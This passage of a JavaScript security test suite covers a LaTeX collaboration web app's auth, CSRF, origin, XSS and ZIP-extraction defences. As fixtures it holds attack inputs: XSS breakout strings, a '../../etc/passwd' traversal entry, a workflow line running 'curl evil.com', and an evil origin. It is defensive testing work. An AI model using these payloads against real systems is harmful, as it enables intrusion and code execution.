  const webSrc = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
  assert.ok(webSrc.includes("generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, false,"), 'web/index.html must generate ECDSA key with extractable: false');
  const getFn = (sig) => {
    const s = webSrc.indexOf(sig);
    let i = webSrc.indexOf('{', s), d = 0;
    for (; i < webSrc.length; i++) {
      if (webSrc[i] === '{') d++;
      else if (webSrc[i] === '}') { d--; if (d === 0) return webSrc.slice(s, i + 1); }
    }
    throw new Error(sig);
  };
  let verifyCalls = 0;
  const mockFetch = async () => {
    verifyCalls++;
    return new Response(JSON.stringify({ valid: false }), { status: 200, headers: { 'Content-Type': 'application/json' } });
  };
  const rtObj = { verifiedCerts: new Map(), negCerts: new Map() };
  const verifyPeerCertViaWorker = new Function(
    'rt', 'state', 'fetch',
    `const RT_CERT_POS_CACHE_MS = 45000; const RT_CERT_NEG_CACHE_MS = 45000; const RT_CERT_NEG_MAX = 200;\n${getFn('async function verifyPeerCertViaWorker(certStr, certSig)')}\nreturn verifyPeerCertViaWorker;`,
  )(rtObj, { csrfToken: 'c' }, mockFetch);
  await verifyPeerCertViaWorker('{}', 'bad-sig-1');
  await verifyPeerCertViaWorker('{}', 'bad-sig-1');
  await verifyPeerCertViaWorker('{}', 'bad-sig-1');
  assert.equal(verifyCalls, 1, 'Negative cache must absorb repeated invalid cert verifications (1 call instead of 3)');
});

await test('v4 Session: 24h TTL & server-side revocation on POST /auth/logout invalidates replayed cookie', async () => {
  assert.equal(SESSION_TTL_SEC, 86400, 'Session TTL must be 24h (86400s)');
  // Mint a fresh session cookie for Bob
  const loginRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/pat', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: 'tok_collab' }),
  }), MOCK_ENV);
  assert.equal(loginRes.status, 200);
  const bobCookie = extractCookiesFromResp(loginRes);

  // Before logout -> /auth/me authenticates
  const meBefore = await (await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/me', {
    method: 'GET', headers: { Origin: WORKER_ORIGIN, Cookie: bobCookie },
  }), MOCK_ENV)).json();
  assert.equal(meBefore.authenticated, true);

  // Logout -> revokes sid server-side
  const outRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/logout', {
    method: 'POST', headers: { Origin: WORKER_ORIGIN, Cookie: bobCookie },
  }), MOCK_ENV);
  assert.equal(outRes.status, 200);

  // Replaying the exact same cookie after logout MUST fail!
  const meAfter = await (await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/me', {
    method: 'GET', headers: { Origin: WORKER_ORIGIN, Cookie: bobCookie },
  }), MOCK_ENV)).json();
  assert.equal(meAfter.authenticated, false, 'Replayed cookie after logout must be rejected');
});

await test('v4.1 PATCH /api/projects/:owner/:repo strips private/visibility/default_branch and rejects non-owner (403)', async () => {
  patchCalls = [];
  // 1) Owner sends forbidden fields only -> rejected 400 NO_ALLOWED_FIELDS, nothing sent to GitHub
  const rOnlyBad = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'PATCH',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf, 'Content-Type': 'application/json' },
    body: JSON.stringify({ private: false, visibility: 'public', default_branch: 'pwn' }),
  }), MOCK_ENV);
  assert.equal(rOnlyBad.status, 400);
  assert.equal(patchCalls.length, 0);

  // 2) Owner sends mixed allowed + forbidden fields -> ONLY allowed fields reach GitHub
  const rMixed = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'PATCH',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf, 'Content-Type': 'application/json' },
    body: JSON.stringify({ description: 'New desc', private: false, visibility: 'public', allow_forking: true }),
  }), MOCK_ENV);
  assert.equal(rMixed.status, 200);
  assert.equal(patchCalls.length, 1);
  assert.deepEqual(patchCalls[0], { description: 'New desc' });

  // 3) Non-owner attempting PATCH /api/projects/:owner/:repo -> 403 FORBIDDEN_NOT_OWNER
  const rNonOwner = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'PATCH',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ description: 'Hijack' }),
  }), MOCK_ENV);
  assert.equal(rNonOwner.status, 403);
  assert.equal((await rNonOwner.json()).error, 'FORBIDDEN_NOT_OWNER');
});

await test('v4.1 Non-admin CANNOT delete ban label via URL OR close ban issue via PATCH {"state":"closed"} (403)', async () => {
  const rDelLbl = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues/12/labels/banned', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  }), MOCK_ENV);
  assert.equal(rDelLbl.status, 403);
  assert.equal((await rDelLbl.json()).error, 'FORBIDDEN_NOT_ADMIN');

  const rClose = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues/12', {
    method: 'PATCH',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ state: 'closed' }),
  }), MOCK_ENV);
  assert.equal(rClose.status, 403);
  assert.equal((await rClose.json()).error, 'FORBIDDEN_NOT_ADMIN');
});

globalThis.fetch = origFetch;

console.log('\n=== 3. Web Client: Real Production Functions (XSS, ZIP, Realtime Anti-Replay & Roles) ===');

const webHtml = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
const collabCjs = fs.readFileSync(path.join(ROOT, 'server', 'collab.cjs'), 'utf8');

function extractFnSource(src, signature) {
  const start = src.indexOf(signature);
  assert.ok(start >= 0, `Could not find ${signature}`);
  let i = src.indexOf('{', start);
  let depth = 0;
  for (; i < src.length; i++) {
    if (src[i] === '{') depth++;
    else if (src[i] === '}') {
      depth--;
      if (depth === 0) return src.slice(start, i + 1);
    }
  }
  throw new Error(`Unclosed braces for ${signature}`);
}

await test('Real safeHexColor from web/index.html neutralizes CSS/HTML breakout payloads', () => {
  const src = extractFnSource(webHtml, 'function safeHexColor(c)');
  const safeHexColor = new Function(`${src}; return safeHexColor;`)();
  assert.equal(safeHexColor('#10b981'), '#10b981');
  assert.equal(safeHexColor('red" onmouseover="alert(1)'), '#2B7DE9');
  assert.equal(safeHexColor('javascript:alert(1)'), '#2B7DE9');
});

// Build a real stored (method 0) binary ZIP buffer in memory to test the REAL extractWebZip function
function buildTestZip(entries) {
  const localParts = [];
  const cdParts = [];
  let offset = 0;
  const enc = new TextEncoder();
  for (const { name, data } of entries) {
    const nb = enc.encode(name);
    const db = typeof data === 'string' ? enc.encode(data) : data;
    const lh = new Uint8Array(30 + nb.length);
    const ldv = new DataView(lh.buffer);
    ldv.setUint32(0, 0x04034b50, true);
    ldv.setUint16(8, 0, true); // stored
    ldv.setUint32(18, db.length, true);
    ldv.setUint32(22, db.length, true);
    ldv.setUint16(26, nb.length, true);
    lh.set(nb, 30);
    localParts.push(lh, db);

    const cd = new Uint8Array(46 + nb.length);
    const cdv = new DataView(cd.buffer);
    cdv.setUint32(0, 0x02014b50, true);
    cdv.setUint16(10, 0, true);
    cdv.setUint32(20, db.length, true);
    cdv.setUint32(24, db.length, true);
    cdv.setUint16(28, nb.length, true);
    cdv.setUint32(42, offset, true);
    cd.set(nb, 46);
    cdParts.push(cd);
    offset += lh.length + db.length;
  }
  const cdSize = cdParts.reduce((s, p) => s + p.length, 0);
  const eocd = new Uint8Array(22);
  const edv = new DataView(eocd.buffer);
  edv.setUint32(0, 0x06054b50, true);
  edv.setUint16(8, entries.length, true);
  edv.setUint16(10, entries.length, true);
  edv.setUint32(12, cdSize, true);
  edv.setUint32(16, offset, true);

  const total = offset + cdSize + 22;
  const out = new Uint8Array(total);
  let pos = 0;
  for (const p of [...localParts, ...cdParts, eocd]) { out.set(p, pos); pos += p.length; }
  return out.buffer;
}

await test('Real extractWebZip from web/index.html filters traversal, .github/ workflows, key files & rejects >300 files', async () => {
  const limitsSrc = webHtml.match(/const ZIP_LIMITS = \{[\s\S]*?\};/)[0];
  const sanSrc = extractFnSource(webHtml, 'function sanitizeArchivePath(raw)');
  const readSrc = extractFnSource(webHtml, 'async function readStreamWithLimit(stream, maxBytes)');
  const extSrc = extractFnSource(webHtml, 'async function extractWebZip(arrayBuffer)');
  const extractWebZip = new Function(`${limitsSrc}\n${sanSrc}\n${readSrc}\n${extSrc}\nreturn extractWebZip;`)();

  const mixedZip = buildTestZip([
    { name: 'main.tex', data: '\\documentclass{article}' },
    { name: '../../etc/passwd', data: 'root:x:0:0' },
    { name: '.github/workflows/compile.yml', data: 'run: curl evil.com' },
    { name: '.latexnc-rt-key.json', data: '{"keyB64":"pwn"}' },
    { name: 'chapters/intro.tex', data: 'Hello' },
  ]);
  const extracted = await extractWebZip(mixedZip);
  assert.deepEqual(extracted.map((f) => f.path).sort(), ['chapters/intro.tex', 'main.tex']);

  // Entry count > 300 must throw
  const tooMany = Array.from({ length: 305 }, (_, i) => ({ name: `f${i}.tex`, data: 'x' }));
  await assert.rejects(() => extractWebZip(buildTestZip(tooMany)), /trop de fichiers/i);
});

// (Realtime ECDSA + impersonation + persistent anti-replay tested end-to-end above with Worker!)

console.log('\n=== 4. Static Security Invariants & Non-Regression ===');

await test('OAuth anti-login-CSRF state check present & ZERO localStorage token writes in web/index.html', () => {
  assert.ok(webHtml.includes('latexnc_oauth_state'), 'OAuth state anti-login-CSRF must be present');
  assert.ok(webHtml.includes('returnedState !== expectedState'), 'OAuth state verification must be enforced');
  assert.ok(!webHtml.includes("localStorage.setItem('latexnc_token'"), 'ZERO localStorage token writes allowed');
  assert.ok(!webHtml.includes("await gh(repoApi(r), { method: 'DELETE' })"), 'No direct GitHub DELETE fallback');
  assert.ok(!webHtml.includes('hRes.json.permissions.push'), 'permissions.push never grants admin');
});

await test('GitHub Actions workflows are pinned to 40-char SHAs with safe env: quoting & CSP locked to same-origin', () => {
  assert.ok(webHtml.includes('actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683'));
  assert.ok(webHtml.includes('xu-cheng/latex-action@e08c6f33b70f42d41e188504699e1a05a1b64234'));
  assert.ok(collabCjs.includes('actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683'));
  assert.ok(collabCjs.includes('xu-cheng/latex-action@e08c6f33b70f42d41e188504699e1a05a1b64234'));
  assert.ok(webHtml.includes("connect-src 'self'"), 'CSP connect-src must include self for same-origin API');
  assert.ok(!webHtml.includes('https://*.workers.dev'));
  assert.ok(!webHtml.includes('OAUTH_PROXY'), 'Frontend must use same-origin relative paths (zero OAUTH_PROXY cross-origin URLs)');
});

console.log('\n=== 5. V5 Phase 1 Tests (Same-Origin Cookies, OAuth Flow & Static Assets Headers) ===');

await test('v5-same-origin-cookie: __Host-lnc_sess uses SameSite=Strict, no Domain, rejects foreign & legacy origins without CORS leak', async () => {
  installMockGitHub();
  const loginRes = await handleRequest(new Request(`${WORKER_ORIGIN}/auth/pat`, {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: 'tok_owner' }),
  }), MOCK_ENV);
  assert.equal(loginRes.status, 200);
  const cookies = loginRes.headers.getSetCookie ? loginRes.headers.getSetCookie() : [loginRes.headers.get('set-cookie') || ''];
  const sessCookie = cookies.find((c) => c.startsWith('__Host-lnc_sess='));
  const csrfCookie = cookies.find((c) => c.startsWith('lnc_csrf='));
  assert.ok(sessCookie, '__Host-lnc_sess must be issued');
  assert.ok(sessCookie.includes('HttpOnly') && sessCookie.includes('Secure') && sessCookie.includes('SameSite=Strict') && sessCookie.includes('Path=/') && !/Domain=/i.test(sessCookie));
  assert.ok(csrfCookie && csrfCookie.includes('Secure') && csrfCookie.includes('SameSite=Strict') && csrfCookie.includes('Path=/'));
  assert.equal(loginRes.headers.get('Access-Control-Allow-Origin'), null, 'Same-origin response must not emit unnecessary ACAO header');
  assert.equal(loginRes.headers.get('Access-Control-Allow-Credentials'), null, 'Same-origin response must not emit ACAC header');

  const cookieHdr = extractCookiesFromResp(loginRes);
  const loginBody = await loginRes.json();

  // Foreign & legacy cross-site origins MUST be rejected (403) with zero CORS headers
  for (const badOrigin of ['https://evil.example', 'https://naim-latexnc.github.io']) {
    const rBad = await handleRequest(new Request(`${WORKER_ORIGIN}/api/projects/alice-owner/thesis-tex`, {
      method: 'DELETE',
      headers: { Origin: badOrigin, Cookie: cookieHdr, 'X-LaTeXNC-CSRF': loginBody.csrfToken },
    }), MOCK_ENV);
    assert.equal(rBad.status, 403);
    assert.equal((await rBad.json()).error, 'ORIGIN_NOT_ALLOWED');
    assert.equal(rBad.headers.get('Access-Control-Allow-Origin'), null);

    const rOpt = await handleRequest(new Request(`${WORKER_ORIGIN}/api/projects`, {
      method: 'OPTIONS',
      headers: { Origin: badOrigin },
    }), MOCK_ENV);
    assert.equal(rOpt.status, 403);
    assert.equal(rOpt.headers.get('Access-Control-Allow-Origin'), null);
  }
  globalThis.fetch = origFetch;
});

await test('v5-oauth-flow: same-origin /auth/config -> /auth/me(unauth) -> /auth/exchange -> /auth/me(auth) -> /auth/logout -> replay blocked', async () => {
  installMockGitHub();
  // 1) Public config endpoint never leaks secrets
  const cfgRes = await handleRequest(new Request(`${WORKER_ORIGIN}/auth/config`, { method: 'GET' }), MOCK_ENV);
  assert.equal(cfgRes.status, 200);
  const cfg = await cfgRes.json();
  assert.equal(cfg.clientId, 'test-client-id');
  assert.equal(cfg.org, 'naim-latexnc');
  assert.equal(cfg.hubRepo, 'latexnc-hub');
  assert.equal(cfg.clientSecret, undefined);
  assert.equal(cfg.GITHUB_CLIENT_SECRET, undefined);
  assert.equal(cfg.SESSION_SECRET, undefined);

  // 2) Unauthenticated /auth/me returns config for 1-click OAuth boot
  const unauthMe = await (await handleRequest(new Request(`${WORKER_ORIGIN}/auth/me`, { method: 'GET' }), MOCK_ENV)).json();
  assert.equal(unauthMe.authenticated, false);
  assert.equal(unauthMe.config.clientId, 'test-client-id');

  // 3) Exchange OAuth code on same-origin
  const exRes = await handleRequest(new Request(`${WORKER_ORIGIN}/auth/exchange`, {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ code: 'valid_owner_code', redirect_uri: `${WORKER_ORIGIN}/` }),
  }), MOCK_ENV);
  assert.equal(exRes.status, 200);
  const exCookie = extractCookiesFromResp(exRes);

  // 4) Authenticated /auth/me restores session
  const authMe = await (await handleRequest(new Request(`${WORKER_ORIGIN}/auth/me`, {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Cookie: exCookie },
  }), MOCK_ENV)).json();
  assert.equal(authMe.authenticated, true);
  assert.equal(authMe.user.login, 'alice-owner');

  // 5) Logout clears cookie with SameSite=Strict & Max-Age=0 and revokes sid
  const outRes = await handleRequest(new Request(`${WORKER_ORIGIN}/auth/logout`, {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Cookie: exCookie },
  }), MOCK_ENV);
  assert.equal(outRes.status, 200);
  const outCookies = outRes.headers.getSetCookie ? outRes.headers.getSetCookie() : [outRes.headers.get('set-cookie') || ''];
  assert.ok(outCookies.some((c) => c.startsWith('__Host-lnc_sess=;') && c.includes('SameSite=Strict') && c.includes('Max-Age=0')));

  // 6) Replayed cookie after logout is rejected
  const afterMe = await (await handleRequest(new Request(`${WORKER_ORIGIN}/auth/me`, {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Cookie: exCookie },
  }), MOCK_ENV)).json();
  assert.equal(afterMe.authenticated, false);
  globalThis.fetch = origFetch;
});

await test('v5-headers: worker/public/_headers, wrangler.toml [assets], and GitHub Pages redirect-only continuity', () => {
  const headersPath = path.join(ROOT, 'worker', 'public', '_headers');
  const wranglerPath = path.join(ROOT, 'worker', 'wrangler.toml');
  const redirectPath = path.join(ROOT, 'web', 'redirect.html');
  const pubIndexPath = path.join(ROOT, 'worker', 'public', 'index.html');

  const hdrTxt = fs.readFileSync(headersPath, 'utf8');
  assert.ok(hdrTxt.includes('Content-Security-Policy:'), '_headers must define CSP');
  assert.ok(hdrTxt.includes("frame-ancestors 'none'"), '_headers CSP must include frame-ancestors none');
  assert.ok(hdrTxt.includes('Strict-Transport-Security:'), '_headers must define HSTS');
  assert.ok(hdrTxt.includes('X-Content-Type-Options: nosniff'), '_headers must define nosniff');
  assert.ok(hdrTxt.includes('X-Frame-Options: DENY'), '_headers must define X-Frame-Options DENY');
  assert.ok(hdrTxt.includes('Referrer-Policy: no-referrer'), '_headers must define no-referrer');
  assert.ok(hdrTxt.includes('Permissions-Policy:'), '_headers must define Permissions-Policy');
  assert.ok(hdrTxt.includes('Cache-Control: public, max-age=0, must-revalidate'), '_headers must revalidate index.html');
  assert.ok(hdrTxt.includes('Cache-Control: public, max-age=31536000, immutable'), '_headers must cache /vendor/* immutable');

  const wrTxt = fs.readFileSync(wranglerPath, 'utf8');
  assert.ok(wrTxt.includes('[assets]'), 'wrangler.toml must define [assets]');
  assert.ok(wrTxt.includes('directory = "./public"'), 'wrangler.toml must point to ./public');
  assert.ok(wrTxt.includes('run_worker_first = ["/api/*", "/auth/*", "/compile"]'), 'wrangler.toml must restrict run_worker_first');
  assert.ok(wrTxt.includes(`ALLOWED_ORIGINS = "${WORKER_ORIGIN}"`), 'wrangler.toml ALLOWED_ORIGINS must be locked to Worker origin');

  const redirTxt = fs.readFileSync(redirectPath, 'utf8');
  assert.ok(redirTxt.includes(`url=${WORKER_ORIGIN}/`), 'redirect.html must meta-refresh to Worker origin');
  assert.ok(!redirTxt.includes('handleRealtimeMessage') && !redirTxt.includes('id="code-editor"'), 'redirect.html must NOT contain app code');
  assert.ok(collabCjs.includes('redirect.html'), 'server/collab.cjs buildHubIndexHtml must publish lightweight redirect');

  if (fs.existsSync(pubIndexPath)) {
    assert.equal(fs.readFileSync(pubIndexPath, 'utf8'), webHtml, 'worker/public/index.html must match web/index.html');
  }
});

await test('Non-regression: all core UI elements remain intact in web/index.html', () => {
  for (const id of [
    'panel-projects', 'panel-editor', 'panel-requests', 'panel-admin',
    'ed-sidebar', 'side-files', 'side-outline', 'code-editor',
    'ed-fmt-bar', 'btn-ed-settings', 'ed-theme-sel', 'btn-quick-preview',
    'pdf-pages-wrap', 'pdf-error-view', 'btn-ed-home', 'collab-proj-modal',
    'new-proj-modal', 'del-proj-modal', 'history-modal', 'diff-modal',
  ]) {
    assert.ok(webHtml.includes(`id="${id}"`), `Missing core UI element #${id}`);
  }
});

console.log(`\nSummary: ${passed} passed, ${failed} failed.`);
if (failed > 0) process.exit(1);
